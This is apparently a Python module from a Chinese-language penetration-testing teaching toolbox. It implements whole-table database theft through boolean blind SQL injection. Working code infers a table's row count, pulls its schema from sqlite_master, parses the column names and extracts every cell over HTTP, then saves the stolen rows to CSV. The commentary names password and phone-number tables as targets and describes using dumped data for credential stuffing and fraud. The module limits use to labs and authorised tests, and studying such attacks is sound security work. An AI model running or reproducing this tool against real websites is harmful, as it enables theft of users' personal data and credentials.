"""
toolbox/core_dump.py
功能 9：数据库脱库（拖库）—— 纯算法层（不依赖 GUI）

============================================================
什么叫"脱库"
============================================================
"脱库"是黑话，正规说法叫 **数据窃取 / 批量导出**。
指的是攻击者通过漏洞，把数据库里某张表的**全部内容**拉走，
典型目标就是 users 表 —— 用户名、密码（或哈希）、手机号、邮箱。

拖走之后干什么？
    撞库：拿这批账号密码去试其他网站（很多人所有网站同一个密码）
    诈骗：有了手机号 + 真实姓名，诈骗成功率暴涨
    勒索：不交钱就公开

历史上几次大的：2011 CSDN 600 万、2014 携程、2016 Yahoo 30 亿。
CSDN 那次尤其出名 —— 因为密码是**明文存**的，不是哈希。

============================================================
本功能走"盲注脱库"，而不是连数据库导出
============================================================
菜单原话是"连接测试数据库，导出表数据"。直连当然最简单：

    SELECT * FROM users          -- 1 次查询，整张表到手

但真实攻击中你**拿不到数据库账号密码**，也连不上 3306 端口
（防火墙挡着、只允许内网访问）。能碰到的只有一个 Web 接口，
而且页面还不回显数据 —— 那就只能靠功能 8 的布尔盲注，一格一格问。

代价是请求数爆炸。拖 users 表（3 行 × 3 列）：

    直连 / 有回显（UNION 注入）  →  3 ~ 4 次请求
    无回显（布尔盲注）          →  约 500 次请求

**差两个数量级。** 这就是"页面多打印一行字"的代价。
也是为什么真实世界里，一次盲注脱库往往要跑几个小时甚至几天 ——
请求太密集会触发 WAF，攻击者必须加延迟，于是更慢。

============================================================
脱库三步走
============================================================
1. 问出有多少行     (SELECT count(*) FROM users)
2. 问出有哪些列     (SELECT sql FROM sqlite_master WHERE name='users')
                    → 拿到 CREATE TABLE 语句 → 正则解析列名
3. 逐行逐列问值     (SELECT name FROM users LIMIT 1 OFFSET 0)
                    (SELECT name FROM users LIMIT 1 OFFSET 1)  ...

第 2 步为什么不直接查列名？SQLite 有 pragma_table_info 可以查，
MySQL 有 information_schema.columns。但都算"高级技巧"，
而且拿建表语句还能顺带看到**字段类型**、**主键**，
信息量更大，所以这里用建表语句解析（更通用）。

============================================================
合规
============================================================
只对**自己的靶场**或拿到书面授权的测试目标使用。
即使只是"查"，未经授权拖走他人数据库在中国也构成
《刑法》285 条非法获取计算机信息系统数据罪。
============================================================
"""
import re
import csv

from .core_blindsqli import blind_query


# ------------------------------------------------------------
# 第 1 步：这张表有多少行
# ------------------------------------------------------------
def guess_row_count(url, table, param="title", false_text="没有找到",
                    error_text="SQL 执行出错", timeout=8.0,
                    stop_event=None, step_cb=None):
    """
    问出表有多少行。

    思路：count(*) 返回的是整数（比如 3），
    但盲注只能问字符串，所以把它当字符串问出来再 int()。
    SQLite 里 substr(3,1,1) 会先把 3 转成 '3'，所以能正常工作。

    返回 (行数 or None, blind_query 的完整结果 dict)
    """
    expr = f"(SELECT count(*) FROM {table})"
    r = blind_query(url, expr, param=param, false_text=false_text,
                    error_text=error_text, timeout=timeout,
                    stop_event=stop_event, step_cb=step_cb)
    if not r["ok"]:
        return None, r
    try:
        return int(r["value"]), r
    except (ValueError, TypeError):
        return None, r


# ------------------------------------------------------------
# 第 2 步：从建表语句里解析列名
# ------------------------------------------------------------
def parse_columns(create_sql):
    """
    从 CREATE TABLE 语句里抠出列名。

    输入: CREATE TABLE users (id INTEGER PRIMARY KEY, name TEXT, password TEXT)
    输出: ['id', 'name', 'password']

    三个坑：
    1. 字段类型可能带括号：DECIMAL(10,2) —— 不能无脑按逗号切，
       要数括号深度，深度为 0 的逗号才是分隔符。
    2. 表级约束混在里面：PRIMARY KEY (id, name) / UNIQUE(...) / FOREIGN KEY ...
       它们不是列，要跳过（用开头关键字判断）。
    3. 列名可能有引号：`order` / "user" / [name] —— 要剥掉。
       （order 是 SQL 关键字，很多表真会用反引号包它）
    """
    if not create_sql:
        return []

    # 取最外层括号里的内容
    m = re.search(r"\(\s*(.*)\s*\)\s*$", create_sql, re.S)
    body = m.group(1) if m else create_sql

    # 按"深度为 0 的逗号"切分，避免误伤 DECIMAL(10,2)
    parts, depth, cur = [], 0, ""
    for ch in body:
        if ch == "(":
            depth += 1
        elif ch == ")":
            depth -= 1
        if ch == "," and depth == 0:
            parts.append(cur)
            cur = ""
        else:
            cur += ch
    parts.append(cur)

    skip_kw = ("primary", "unique", "foreign", "check", "constraint", "index")
    names = []
    for p in parts:
        p = p.strip()
        if not p:
            continue
        low = p.lower()
        if low.startswith(skip_kw):
            continue
        # 取第一个标识符，顺手剥掉 ` " [ ] 四种引号
        mm = re.match(r'[`"\[\']?([A-Za-z_][A-Za-z0-9_$]*)[`"\[\']?', p)
        if mm:
            names.append(mm.group(1))
    return names


def guess_columns(url, table, param="title", false_text="没有找到",
                  error_text="SQL 执行出错", timeout=8.0,
                  stop_event=None, step_cb=None):
    """
    问出这张表有哪些列：先猜建表语句，再解析列名。
    返回 (列名列表 or None, blind_query 结果 dict)
    """
    expr = f"(SELECT sql FROM sqlite_master WHERE name='{table}')"
    r = blind_query(url, expr, param=param, false_text=false_text,
                    error_text=error_text, timeout=timeout,
                    stop_event=stop_event, step_cb=step_cb)
    if not r["ok"]:
        return None, r
    cols = parse_columns(r["value"])
    return cols, r


# ------------------------------------------------------------
# 第 3 步：把整张表拖出来
# ------------------------------------------------------------
def dump_table(url, table, param="title", false_text="没有找到",
               error_text="SQL 执行出错", timeout=8.0,
               max_rows=50, columns=None,
               progress_cb=None, cell_cb=None, step_cb=None,
               cols_cb=None, stop_event=None):
    """
    把一张表整个问出来。

    三个阶段的进度都会回调出去，UI 才能显示"现在在干嘛"：
        progress_cb(stage, done, total, msg)
            stage: "count" 猜行数 / "cols" 猜列名 / "dump" 拖数据
        cols_cb(cols)
            列名确定后回调一次。UI 需要它来**动态建表格列** ——
            拖之前根本不知道这张表有哪些字段
        cell_cb(row_idx, col, value, total_requests)
            每问出一格就回调一次，UI 可以立刻把那格填上 ——
            看着数据一格一格被偷出来，比最后一次性显示震撼得多
        step_cb(info)
            每发一次 HTTP 请求回调一次（做过程日志用，很频繁）

    返回 {"ok", "columns", "rows", "requests", "error"}
        rows 是 [{列名: 值}, ...]，顺序和表里一致
    """
    stats = {"requests": 0}

    def _step(info):
        stats["requests"] += 1
        if step_cb:
            info["total"] = stats["requests"]
            step_cb(info)

    def _prog(stage, done, total, msg=""):
        if progress_cb:
            progress_cb(stage, done, total, msg)

    # ---- 阶段 1：问有多少行 ----
    _prog("count", 0, 1, f"正在问 {table} 表有多少行 ...")
    n, r = guess_row_count(url, table, param=param, false_text=false_text,
                           error_text=error_text, timeout=timeout,
                           stop_event=stop_event, step_cb=_step)
    if n is None:
        err = r.get("error", "未知原因")
        return {"ok": False, "columns": [], "rows": [],
                "requests": stats["requests"],
                "error": f"问不出行数：{err}"}
    if n <= 0:
        return {"ok": False, "columns": [], "rows": [],
                "requests": stats["requests"], "error": "表里没有数据"}
    capped = min(n, max_rows)
    _prog("count", 1, 1, f"{table} 表有 {n} 行" +
          (f"（本次最多拖 {max_rows} 行）" if capped < n else ""))

    # ---- 阶段 2：问有哪些列 ----
    if columns:
        cols = list(columns)
        _prog("cols", 1, 1, "使用手动指定的列：" + ", ".join(cols))
    else:
        _prog("cols", 0, 1, "正在问表结构（CREATE TABLE 语句）...")
        cols, r = guess_columns(url, table, param=param,
                                false_text=false_text,
                                error_text=error_text, timeout=timeout,
                                stop_event=stop_event, step_cb=_step)
        if not cols:
            err = r.get("error", "建表语句解析不出列名")
            return {"ok": False, "columns": [], "rows": [],
                    "requests": stats["requests"], "error": err}
        _prog("cols", 1, 1, "表结构：" + ", ".join(cols))

    # 列名确定了，通知 UI 去动态建表格列
    if cols_cb:
        cols_cb(cols)

    # ---- 阶段 3：逐行逐列把值问出来 ----
    rows = [{c: "" for c in cols} for _ in range(capped)]
    total_cells = capped * len(cols)
    done = 0

    for i in range(capped):
        for col in cols:
            if stop_event and stop_event.is_set():
                return {"ok": False, "columns": cols, "rows": rows,
                        "requests": stats["requests"], "error": "已停止"}
            expr = f"(SELECT {col} FROM {table} LIMIT 1 OFFSET {i})"
            r = blind_query(url, expr, param=param, false_text=false_text,
                            error_text=error_text, timeout=timeout,
                            stop_event=stop_event, step_cb=_step)
            val = r["value"] if r["ok"] else ""
            rows[i][col] = val
            done += 1
            if cell_cb:
                cell_cb(i, col, val, stats["requests"])
            _prog("dump", done, total_cells,
                  f"第 {i + 1} 行 · {col} = {val or '(空)'}")

    return {"ok": True, "columns": cols, "rows": rows,
            "requests": stats["requests"], "error": ""}


# ------------------------------------------------------------
# 导出 CSV
# ------------------------------------------------------------
def save_csv(rows, columns, path):
    """
    导出成 CSV。用 utf-8-sig 编码 ——
    带 BOM，否则 Excel 打开中文全是乱码（这个坑很常见）。
    """
    with open(path, "w", newline="", encoding="utf-8-sig") as f:
        w = csv.DictWriter(f, fieldnames=columns, extrasaction="ignore")
        w.writeheader()
        for r in rows:
            w.writerow(r)


# ------------------------------------------------------------
# 成本对比（教学用：有回显 vs 无回显，差多少）
# ------------------------------------------------------------
def estimate_cost(n_rows, n_cols, avg_len=8):
    """
    估算拖一张表要发多少次请求，三种打法对比。

    - union：有回显，一次请求能带出整行（甚至整个表），按行数算
    - binary：布尔盲注 + 二分法（本功能的做法）
              每格 = 猜长度(约7) + 每字符二分(约7)
    - brute ：布尔盲注 + 逐字符暴力枚举（功能 8 注释里对比过的笨办法）
              每字符平均要试 48 次
    """
    cells = n_rows * n_cols
    return {
        "union": n_rows,                              # 一次拿一行
        "binary": cells * (7 + avg_len * 7),          # 二分
        "brute": cells * (7 + avg_len * 48),          # 暴力
        "cells": cells,
    }
